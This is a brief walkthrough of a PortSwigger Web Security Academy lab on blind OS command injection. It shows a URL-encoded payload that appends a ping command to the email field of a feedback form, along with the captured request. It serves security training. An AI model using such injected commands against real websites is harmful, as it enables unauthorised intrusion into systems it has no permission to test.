> **Platform:** PortSwigger Web Security Academy  
> **Module:** Command Injection
> **Lab:** Blind OS command injection with time delays
> **Link:** https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays
> **Goal:** Find out which field is vulnerable to OS Command Injection
---

## Methodology
1. Open the submit feedback form and capture the request in burp suite repeater.
2. Since the command injection is blind, use the following payload (url encoded).
`%26ping+-c+10+127.0.0.1+%26+%23` 
3. Try this payload on all the fields one by one. On email, it took quite some time to respond, so it was confirmed that email field is vulnerable to OS command injection.
![burpsuite ss and web view](images/1.png)

```
csrf=FAd1tzBFMoFQAChPvFakEf1h4v13c0md&name=yoo&email=yoo%40mail.com%26ping+-c+10+127.0.0.1+%26+%23&subject=yoo&message=yoo
```
